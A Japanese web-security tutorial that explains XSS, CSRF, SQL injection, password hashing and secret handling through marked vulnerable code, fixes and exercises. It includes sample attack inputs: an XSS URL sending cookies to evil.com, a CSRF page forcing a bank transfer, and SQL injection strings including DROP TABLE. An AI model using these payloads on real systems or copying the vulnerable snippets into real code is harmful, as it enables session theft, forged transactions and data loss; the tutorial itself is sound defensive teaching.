# セキュリティ基礎

## 学習目標

- Webアプリケーションの主要な脆弱性（OWASP Top 10）を理解する
- XSS、CSRF、SQLインジェクションの仕組みと対策を学ぶ
- パスワードの安全な管理方法を理解する
- 環境変数を使った秘密情報の管理ができる

## 前提知識

- HTML、JavaScript、Pythonの基本
- HTTPリクエスト/レスポンスの基本
- データベース操作の基本

## はじめに

セキュリティは「後から追加するもの」ではなく、「最初から考慮すべきもの」です。

このチュートリアルでは、Webアプリケーション開発で最もよく遭遇するセキュリティの問題と、その対策を学びます。

## 1. XSS（クロスサイトスクリプティング）

### XSSとは

XSS（Cross-Site Scripting）は、攻撃者が悪意のあるスクリプトをWebページに埋め込む攻撃です。

### 攻撃の仕組み

```html
<!-- 脆弱なコード: ユーザー入力をそのまま表示 -->
<script>
    const userName = "<?php echo $_GET['name']; ?>";
    document.write("こんにちは、" + userName + "さん");
</script>
```

攻撃者がURLを以下のように細工した場合：
```
https://example.com/page?name=<script>document.location='https://evil.com/steal?cookie='+document.cookie</script>
```

このURLをクリックしたユーザーのCookie（セッション情報）が盗まれます。

### ❌ 脆弱なコード例

#### JavaScript（DOM操作）

```javascript
// ❌ 脆弱: innerHTMLでユーザー入力を直接挿入
function displaySearchResult(query) {
    const resultDiv = document.getElementById("result");
    resultDiv.innerHTML = `検索キーワード: ${query}`;
}

// 攻撃者が query = "<img src=x onerror='alert(document.cookie)'>" を入力すると実行される
```

#### React

```jsx
// ❌ 脆弱: dangerouslySetInnerHTMLの使用
function Comment({ content }) {
    return (
        <div dangerouslySetInnerHTML={{ __html: content }} />
    );
}
```

#### Python（FastAPI）

```python
# ❌ 脆弱: HTMLを直接返す
from fastapi import FastAPI
from fastapi.responses import HTMLResponse

@app.get("/greet", response_class=HTMLResponse)
async def greet(name: str):
    return f"<h1>こんにちは、{name}さん</h1>"
```

### ✅ 対策

#### JavaScript

```javascript
// ✅ 安全: textContentを使う（HTMLとして解釈されない）
function displaySearchResult(query) {
    const resultDiv = document.getElementById("result");
    resultDiv.textContent = `検索キーワード: ${query}`;
}

// ✅ 安全: エスケープ関数を使う
function escapeHtml(text) {
    const div = document.createElement("div");
    div.textContent = text;
    return div.innerHTML;
}

function displaySearchResult(query) {
    const resultDiv = document.getElementById("result");
    resultDiv.innerHTML = `検索キーワード: ${escapeHtml(query)}`;
}
```

#### React

```jsx
// ✅ 安全: Reactは自動的にエスケープする
function Comment({ content }) {
    return (
        <div>{content}</div>  // 自動的にエスケープされる
    );
}

// どうしてもHTMLを表示したい場合は、サニタイズライブラリを使用
import DOMPurify from "dompurify";

function Comment({ content }) {
    const sanitized = DOMPurify.sanitize(content);
    return (
        <div dangerouslySetInnerHTML={{ __html: sanitized }} />
    );
}
```

#### Python（FastAPI）

```python
# ✅ 安全: テンプレートエンジンの自動エスケープを利用
from fastapi import FastAPI, Request
from fastapi.templating import Jinja2Templates

templates = Jinja2Templates(directory="templates")

@app.get("/greet")
async def greet(request: Request, name: str):
    # Jinja2は自動的にエスケープする
    return templates.TemplateResponse(
        "greet.html",
        {"request": request, "name": name}
    )
```

```html
<!-- templates/greet.html -->
<h1>こんにちは、{{ name }}さん</h1>  <!-- 自動エスケープ -->
```

### XSS対策のまとめ

| 方法 | 説明 |
|------|------|
| 出力時のエスケープ | `<` → `&lt;`、`>` → `&gt;` などに変換 |
| `textContent`を使う | `innerHTML`の代わりに使う |
| フレームワークの機能を使う | React、Vue、Jinja2は自動エスケープ |
| サニタイズライブラリ | DOMPurifyなどでHTMLを安全化 |
| CSP（Content Security Policy） | 許可するスクリプトを制限 |

## 2. CSRF（クロスサイトリクエストフォージェリ）

### CSRFとは

CSRF（Cross-Site Request Forgery）は、ユーザーが意図しないリクエストを強制的に実行させる攻撃です。

### 攻撃の仕組み

1. ユーザーが銀行サイトにログインしている（セッションCookieがある）
2. ユーザーが攻撃者のサイトにアクセス
3. 攻撃者のサイトに以下のようなHTMLがある：

```html
<!-- 攻撃者のサイト -->
<img src="https://bank.example.com/transfer?to=attacker&amount=100000" />

<!-- または -->
<form id="evilForm" action="https://bank.example.com/transfer" method="POST">
    <input type="hidden" name="to" value="attacker" />
    <input type="hidden" name="amount" value="100000" />
</form>
<script>
    document.getElementById("evilForm").submit();
</script>
```

4. ユーザーのブラウザが銀行サイトへリクエストを送信（Cookieも送られる）
5. 銀行サイトは正規のリクエストと区別できない

### ❌ 脆弱なコード例

```python
# ❌ 脆弱: CSRF対策なし
from fastapi import FastAPI, Form

@app.post("/transfer")
async def transfer(to: str = Form(), amount: int = Form()):
    # 送金処理（CSRF対策なし）
    execute_transfer(to, amount)
    return {"message": "送金完了"}
```

### ✅ 対策

#### CSRFトークンを使う

```python
# ✅ 安全: CSRFトークンで保護
from fastapi import FastAPI, Form, Request, HTTPException
from fastapi.templating import Jinja2Templates
import secrets

app = FastAPI()
templates = Jinja2Templates(directory="templates")

# セッションにCSRFトークンを保存（実際はセッション管理ライブラリを使用）
csrf_tokens = {}

@app.get("/transfer-form")
async def transfer_form(request: Request):
    # CSRFトークンを生成
    token = secrets.token_urlsafe(32)
    # セッションに保存（簡略化のため辞書を使用）
    session_id = request.cookies.get("session_id")
    csrf_tokens[session_id] = token

    return templates.TemplateResponse(
        "transfer.html",
        {"request": request, "csrf_token": token}
    )

@app.post("/transfer")
async def transfer(
    request: Request,
    to: str = Form(),
    amount: int = Form(),
    csrf_token: str = Form()
):
    # CSRFトークンを検証
    session_id = request.cookies.get("session_id")
    expected_token = csrf_tokens.get(session_id)

    if not expected_token or csrf_token != expected_token:
        raise HTTPException(status_code=403, detail="Invalid CSRF token")

    # 送金処理
    execute_transfer(to, amount)
    return {"message": "送金完了"}
```

```html
<!-- templates/transfer.html -->
<form action="/transfer" method="POST">
    <input type="hidden" name="csrf_token" value="{{ csrf_token }}" />
    <input type="text" name="to" placeholder="送金先" />
    <input type="number" name="amount" placeholder="金額" />
    <button type="submit">送金</button>
</form>
```

#### SameSite Cookie属性を使う

```python
# ✅ 安全: SameSite属性でCookieを保護
from fastapi import FastAPI, Response

@app.post("/login")
async def login(response: Response, username: str, password: str):
    # 認証処理...
    session_id = create_session(username)

    # SameSite=StrictでクロスサイトからのリクエストにCookieを送らない
    response.set_cookie(
        key="session_id",
        value=session_id,
        httponly=True,      # JavaScriptからアクセス不可
        secure=True,        # HTTPS のみ
        samesite="strict"   # クロスサイトリクエストにCookieを送らない
    )
    return {"message": "ログイン成功"}
```

### CSRF対策のまとめ

| 方法 | 説明 |
|------|------|
| CSRFトークン | フォームに一意のトークンを埋め込み、サーバーで検証 |
| SameSite Cookie | `SameSite=Strict`または`Lax`を設定 |
| Refererチェック | リクエスト元が自サイトか確認（補助的） |
| カスタムヘッダー | APIリクエストにカスタムヘッダーを要求（AJAX向け） |

## 3. SQLインジェクション

### SQLインジェクションとは

ユーザー入力をSQLクエリに直接埋め込むことで、意図しないSQLを実行させる攻撃です。

### 攻撃の仕組み

```python
# ❌ 脆弱なコード
def login(username: str, password: str):
    query = f"SELECT * FROM users WHERE username = '{username}' AND password = '{password}'"
    result = db.execute(query)
    return result
```

攻撃者が以下のように入力した場合：
- username: `admin' --`
- password: （何でもよい）

実行されるSQL：
```sql
SELECT * FROM users WHERE username = 'admin' --' AND password = '...'
```

`--` 以降はコメントとして無視されるため、パスワードなしでログインできてしまいます。

さらに危険な攻撃：
- username: `'; DROP TABLE users; --`

```sql
SELECT * FROM users WHERE username = ''; DROP TABLE users; --' AND password = '...'
```

usersテーブルが削除されてしまいます。

### ❌ 脆弱なコード例

```python
# ❌ 脆弱: 文字列結合でSQLを構築
def get_user(user_id: str):
    query = f"SELECT * FROM users WHERE id = {user_id}"
    return db.execute(query).fetchone()

# ❌ 脆弱: f-stringでSQLを構築
def search_products(keyword: str):
    query = f"SELECT * FROM products WHERE name LIKE '%{keyword}%'"
    return db.execute(query).fetchall()
```

```javascript
// ❌ 脆弱: 文字列結合でSQLを構築
async function getUser(userId) {
    const query = `SELECT * FROM users WHERE id = ${userId}`;
    return await db.query(query);
}
```

### ✅ 対策

#### パラメータ化クエリ（プリペアドステートメント）を使う

```python
# ✅ 安全: パラメータ化クエリ（SQLite）
import sqlite3

def get_user(user_id: int):
    conn = sqlite3.connect("database.db")
    cursor = conn.cursor()
    # ? がプレースホルダー、値はタプルで渡す
    cursor.execute("SELECT * FROM users WHERE id = ?", (user_id,))
    return cursor.fetchone()

# ✅ 安全: パラメータ化クエリ（PostgreSQL with psycopg2）
import psycopg2

def search_products(keyword: str):
    conn = psycopg2.connect("...")
    cursor = conn.cursor()
    # %s がプレースホルダー
    cursor.execute(
        "SELECT * FROM products WHERE name LIKE %s",
        (f"%{keyword}%",)
    )
    return cursor.fetchall()
```

#### ORMを使う

```python
# ✅ 安全: SQLAlchemy ORM
from sqlalchemy.orm import Session
from models import User, Product

def get_user(db: Session, user_id: int):
    return db.query(User).filter(User.id == user_id).first()

def search_products(db: Session, keyword: str):
    return db.query(Product).filter(
        Product.name.contains(keyword)
    ).all()
```

```python
# ✅ 安全: Django ORM
from myapp.models import User, Product

def get_user(user_id: int):
    return User.objects.filter(id=user_id).first()

def search_products(keyword: str):
    return Product.objects.filter(name__icontains=keyword)
```

### SQLインジェクション対策のまとめ

| 方法 | 説明 |
|------|------|
| パラメータ化クエリ | プレースホルダーを使い、値を別途渡す |
| ORMを使う | SQLAlchemy、Django ORMなど |
| 入力値の検証 | 数値は数値型に変換、文字数制限など |
| 最小権限の原則 | DBユーザーの権限を必要最小限に |

## 4. パスワードの安全な管理

### ❌ やってはいけないこと

```python
# ❌ 平文でパスワードを保存
def create_user(username: str, password: str):
    db.execute(
        "INSERT INTO users (username, password) VALUES (?, ?)",
        (username, password)  # 平文！
    )

# ❌ 弱いハッシュアルゴリズム
import hashlib

def create_user(username: str, password: str):
    password_hash = hashlib.md5(password.encode()).hexdigest()  # MD5は危険
    db.execute(
        "INSERT INTO users (username, password_hash) VALUES (?, ?)",
        (username, password_hash)
    )

# ❌ ソルトなしのハッシュ
def create_user(username: str, password: str):
    password_hash = hashlib.sha256(password.encode()).hexdigest()  # ソルトなし
    # 同じパスワードは同じハッシュになる（レインボーテーブル攻撃に弱い）
```

### ✅ 安全なパスワード管理

```python
# ✅ 安全: bcryptを使う
import bcrypt

def hash_password(password: str) -> str:
    # bcryptは自動的にソルトを生成・付与する
    salt = bcrypt.gensalt(rounds=12)  # rounds=12で計算コストを調整
    hashed = bcrypt.hashpw(password.encode("utf-8"), salt)
    return hashed.decode("utf-8")

def verify_password(password: str, hashed: str) -> bool:
    return bcrypt.checkpw(
        password.encode("utf-8"),
        hashed.encode("utf-8")
    )

# 使用例
def create_user(username: str, password: str):
    password_hash = hash_password(password)
    db.execute(
        "INSERT INTO users (username, password_hash) VALUES (?, ?)",
        (username, password_hash)
    )

def login(username: str, password: str):
    user = db.execute(
        "SELECT * FROM users WHERE username = ?",
        (username,)
    ).fetchone()

    if user and verify_password(password, user["password_hash"]):
        return create_session(user["id"])
    else:
        raise AuthenticationError("Invalid credentials")
```

```python
# ✅ 安全: passlib（より高機能）
from passlib.context import CryptContext

# パスワードハッシュの設定
pwd_context = CryptContext(
    schemes=["bcrypt"],
    deprecated="auto"
)

def hash_password(password: str) -> str:
    return pwd_context.hash(password)

def verify_password(password: str, hashed: str) -> bool:
    return pwd_context.verify(password, hashed)
```

### パスワード管理のベストプラクティス

| ポイント | 説明 |
|----------|------|
| bcrypt/argon2を使う | 専用のパスワードハッシュアルゴリズムを使用 |
| ソルトを使う | bcryptは自動、手動の場合はランダムなソルト |
| ストレッチングを行う | rounds/iterationsで計算コストを上げる |
| パスワードポリシー | 最低8文字、大文字小文字数字記号の組み合わせ |
| レート制限 | ログイン試行回数を制限（ブルートフォース対策） |

## 5. 環境変数による秘密情報の管理

### ❌ やってはいけないこと

```python
# ❌ ソースコードに秘密情報を直書き
API_KEY = "sk-1234567890abcdef"
DB_PASSWORD = "super_secret_password"
JWT_SECRET = "my-jwt-secret-key"

# ❌ 設定ファイルをGitにコミット
# config.json
{
    "api_key": "sk-1234567890abcdef",
    "db_password": "super_secret_password"
}
```

### ✅ 環境変数を使う

#### 1. `.env`ファイルを作成

```bash
# .env（このファイルはGitにコミットしない！）
API_KEY=sk-1234567890abcdef
DB_HOST=localhost
DB_USER=myapp
DB_PASSWORD=super_secret_password
JWT_SECRET=very-long-random-string-here
```

#### 2. `.gitignore`に追加

```bash
# .gitignore
.env
.env.local
.env.*.local
*.pem
*.key
```

#### 3. コードから環境変数を読み込む

```python
# Python: python-dotenv を使う
from dotenv import load_dotenv
import os

# .envファイルを読み込む
load_dotenv()

# 環境変数を取得
API_KEY = os.getenv("API_KEY")
DB_HOST = os.getenv("DB_HOST", "localhost")  # デフォルト値
DB_USER = os.getenv("DB_USER")
DB_PASSWORD = os.getenv("DB_PASSWORD")

# 必須の環境変数をチェック
if not API_KEY:
    raise ValueError("API_KEY environment variable is required")
```

```javascript
// JavaScript/Node.js: dotenv を使う
require("dotenv").config();

const API_KEY = process.env.API_KEY;
const DB_HOST = process.env.DB_HOST || "localhost";
const DB_PASSWORD = process.env.DB_PASSWORD;

if (!API_KEY) {
    throw new Error("API_KEY environment variable is required");
}
```

#### 4. 設定をモジュール化する

```python
# config.py
from dotenv import load_dotenv
import os

load_dotenv()

class Config:
    # APIキー
    API_KEY = os.getenv("API_KEY")

    # データベース
    DB_HOST = os.getenv("DB_HOST", "localhost")
    DB_PORT = int(os.getenv("DB_PORT", "5432"))
    DB_USER = os.getenv("DB_USER")
    DB_PASSWORD = os.getenv("DB_PASSWORD")
    DB_NAME = os.getenv("DB_NAME")

    @classmethod
    def get_database_url(cls):
        return f"postgresql://{cls.DB_USER}:{cls.DB_PASSWORD}@{cls.DB_HOST}:{cls.DB_PORT}/{cls.DB_NAME}"

    # JWT
    JWT_SECRET = os.getenv("JWT_SECRET")
    JWT_EXPIRY_HOURS = int(os.getenv("JWT_EXPIRY_HOURS", "24"))

    @classmethod
    def validate(cls):
        """必須の環境変数をチェック"""
        required = ["API_KEY", "DB_USER", "DB_PASSWORD", "JWT_SECRET"]
        missing = [key for key in required if not getattr(cls, key)]
        if missing:
            raise ValueError(f"Missing required environment variables: {missing}")

# アプリケーション起動時に検証
Config.validate()
```

```python
# 使用例
from config import Config

def call_external_api():
    response = requests.get(
        "https://api.example.com/data",
        headers={"Authorization": f"Bearer {Config.API_KEY}"}
    )
    return response.json()
```

### 環境変数管理のベストプラクティス

| ポイント | 説明 |
|----------|------|
| `.env`をGitにコミットしない | `.gitignore`に必ず追加 |
| `.env.example`を用意する | 必要な環境変数の一覧（値は空）をコミット |
| 必須チェックを行う | 起動時に必要な環境変数があるか確認 |
| デフォルト値を設定 | 開発環境用のデフォルト値を設定（本番用は設定しない） |
| 秘密情報は暗号化 | 本番環境ではAWS Secrets Manager等を使用 |

### `.env.example`の例

```bash
# .env.example（これはGitにコミットする）
# 以下の環境変数を設定してください

# API設定
API_KEY=your-api-key-here

# データベース設定
DB_HOST=localhost
DB_PORT=5432
DB_USER=
DB_PASSWORD=
DB_NAME=

# JWT設定
JWT_SECRET=generate-a-long-random-string
JWT_EXPIRY_HOURS=24
```

## 6. 実践演習

### 演習1: XSS対策

以下のコードをXSSから保護してください。

```javascript
// ❌ 脆弱なコード
function displayComment(comment) {
    const container = document.getElementById("comments");
    container.innerHTML += `
        <div class="comment">
            <strong>${comment.author}</strong>
            <p>${comment.text}</p>
        </div>
    `;
}
```

<details>
<summary>解答例</summary>

```javascript
// ✅ 安全なコード
function escapeHtml(text) {
    const div = document.createElement("div");
    div.textContent = text;
    return div.innerHTML;
}

function displayComment(comment) {
    const container = document.getElementById("comments");
    const commentDiv = document.createElement("div");
    commentDiv.className = "comment";

    const authorStrong = document.createElement("strong");
    authorStrong.textContent = comment.author;

    const textP = document.createElement("p");
    textP.textContent = comment.text;

    commentDiv.appendChild(authorStrong);
    commentDiv.appendChild(textP);
    container.appendChild(commentDiv);
}
```

</details>

### 演習2: SQLインジェクション対策

以下のコードをSQLインジェクションから保護してください。

```python
# ❌ 脆弱なコード
def search_users(name: str, email: str):
    query = f"""
        SELECT * FROM users
        WHERE name LIKE '%{name}%'
        AND email LIKE '%{email}%'
    """
    return db.execute(query).fetchall()
```

<details>
<summary>解答例</summary>

```python
# ✅ 安全なコード（パラメータ化クエリ）
def search_users(name: str, email: str):
    query = """
        SELECT * FROM users
        WHERE name LIKE ?
        AND email LIKE ?
    """
    return db.execute(query, (f"%{name}%", f"%{email}%")).fetchall()
```

</details>

### 演習3: パスワードハッシュ

bcryptを使ってパスワードをハッシュ化する関数を実装してください。

```python
# 以下を実装してください
def create_user(username: str, password: str):
    # パスワードをハッシュ化して保存
    pass

def authenticate(username: str, password: str):
    # パスワードを検証してログイン
    pass
```

<details>
<summary>解答例</summary>

```python
import bcrypt
import sqlite3

def hash_password(password: str) -> str:
    salt = bcrypt.gensalt(rounds=12)
    hashed = bcrypt.hashpw(password.encode("utf-8"), salt)
    return hashed.decode("utf-8")

def verify_password(password: str, hashed: str) -> bool:
    return bcrypt.checkpw(
        password.encode("utf-8"),
        hashed.encode("utf-8")
    )

def create_user(username: str, password: str):
    password_hash = hash_password(password)
    conn = sqlite3.connect("app.db")
    cursor = conn.cursor()
    cursor.execute(
        "INSERT INTO users (username, password_hash) VALUES (?, ?)",
        (username, password_hash)
    )
    conn.commit()
    conn.close()

def authenticate(username: str, password: str):
    conn = sqlite3.connect("app.db")
    conn.row_factory = sqlite3.Row
    cursor = conn.cursor()
    cursor.execute(
        "SELECT * FROM users WHERE username = ?",
        (username,)
    )
    user = cursor.fetchone()
    conn.close()

    if user and verify_password(password, user["password_hash"]):
        return dict(user)
    return None
```

</details>

## まとめ

| 脆弱性 | 対策 |
|--------|------|
| XSS | 出力時のエスケープ、CSP、サニタイズ |
| CSRF | CSRFトークン、SameSite Cookie |
| SQLインジェクション | パラメータ化クエリ、ORM |
| パスワード漏洩 | bcrypt/argon2でハッシュ化 |
| 秘密情報漏洩 | 環境変数、Secrets Manager |

## セキュリティチェックリスト

- [ ] ユーザー入力を表示する際にエスケープしているか
- [ ] フォームにCSRFトークンを含めているか
- [ ] SQLクエリはパラメータ化しているか、ORMを使っているか
- [ ] パスワードはbcrypt/argon2でハッシュ化しているか
- [ ] 秘密情報は環境変数で管理しているか
- [ ] `.env`ファイルは`.gitignore`に追加されているか
- [ ] HTTPSを使用しているか（本番環境）
- [ ] Cookieに`HttpOnly`、`Secure`、`SameSite`を設定しているか

## 次のステップ

次のチュートリアルでは、AI生成コードをレビューするためのチェックリストを学びます：
- [AIコードレビューチェックリスト](04_ai_code_review.md)

## 参考リソース

- [OWASP Top 10](https://owasp.org/Top10/ja/)
- [OWASP Cheat Sheet Series](https://cheatsheetseries.owasp.org/)
- [IPA 安全なウェブサイトの作り方](https://www.ipa.go.jp/security/vuln/websecurity.html)
- [MDN Web Security](https://developer.mozilla.org/ja/docs/Web/Security)
